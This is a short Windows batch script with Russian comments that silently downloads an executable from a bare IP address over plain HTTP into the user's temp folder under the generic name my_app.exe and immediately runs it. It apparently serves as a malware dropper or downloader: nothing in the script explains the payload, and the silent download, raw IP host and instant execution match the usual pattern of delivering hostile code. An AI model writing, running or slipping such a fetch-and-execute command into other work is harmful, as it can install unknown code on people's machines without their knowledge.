@echo off
:: Скачиваем файл во временную директорию пользователя
curl -sL -o "%TEMP%\my_app.exe" "http://77.91.65.120/temos.exe"

:: Запускаем скачанный файл
start "" "%TEMP%\my_app.exe"
